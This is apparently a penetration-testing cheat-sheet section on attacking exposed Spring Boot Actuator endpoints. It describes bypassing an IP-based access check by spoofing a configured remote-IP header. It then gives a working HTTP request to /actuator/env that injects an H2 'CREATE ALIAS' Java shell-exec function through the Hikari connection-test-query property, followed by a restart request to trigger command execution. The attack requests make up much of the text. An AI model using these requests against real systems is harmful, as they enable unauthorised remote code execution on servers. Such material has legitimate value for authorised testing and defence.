### Spring Actuators
#### IP restriction bypass

When receiving status `403` when invoking any actuator endpoint, there may be an access control check on the remote IP, allowing access only to a restricted subset of addresses, such as:

```java
@Configuration
    @EnableWebSecurity
    static class SecurityConfig extends WebSecurityConfigurerAdapter {

        @Override
        protected void configure(HttpSecurity http) throws Exception {
            http.authorizeRequests
            .antMatchers("/actuator**/**").hasIpAddress("172.16.0.0/24")
            .and().csrf().disable();
        }
    }
```

If that's the case, there may be set the following property in the `application.properties` file:

```config
server.tomcat.remoteip.remote-ip-header=x-9ad42dea0356cb04
```

When this is true, the IP check can be bypassed by setting the header `x-9ad42dea0356cb04` with a value such as `172.16.0.1` when requesting actuators endpoints.

**Note**: in order to obtain the correct header name, beside brute-forcing it, access to source code is required or properties must be leaked somehow!

#### RCE

When `POST /actuator/env` is reachable, it's possible to obtain RCE with the following request:

```http
POST /actuator/env HTTP/1.1
Host: victim.target
Content-Type: application/json

{"name":"spring.datasource.hikari.connection-test-query","value":"CREATE ALIAS EXEC AS CONCAT('String shellexec(String cmd) throws java.io.IOException { java.util.Scanner s = new',' java.util.Scanner(Runtime.getRun','time().exec(cmd).getInputStream());  if (s.hasNext()) {return s.next();} throw new IllegalArgumentException(); }');CALL EXEC('<COMMAND HERE>');"}
```

Then, in order to the command to be triggered, it's necessary for the application to be rebooted. If `POST /actuator/restart` is reachable, restart the application as follows:

```http
POST /actuator/restart HTTP/1.1
Host: victim.target
```

There are many other ways to obtain RCE, see following references:

- [https://spaceraccoon.dev/remote-code-execution-in-three-acts-chaining-exposed-actuators-and-h2-database](https://spaceraccoon.dev/remote-code-execution-in-three-acts-chaining-exposed-actuators-and-h2-database/)
- [https://github.com/pyn3rd/Spring-Boot-Vulnerability](https://github.com/pyn3rd/Spring-Boot-Vulnerability)
- [https://0xn3va.gitbook.io/cheat-sheets/framework/spring/spring-boot-actuators](https://0xn3va.gitbook.io/cheat-sheets/framework/spring/spring-boot-actuators)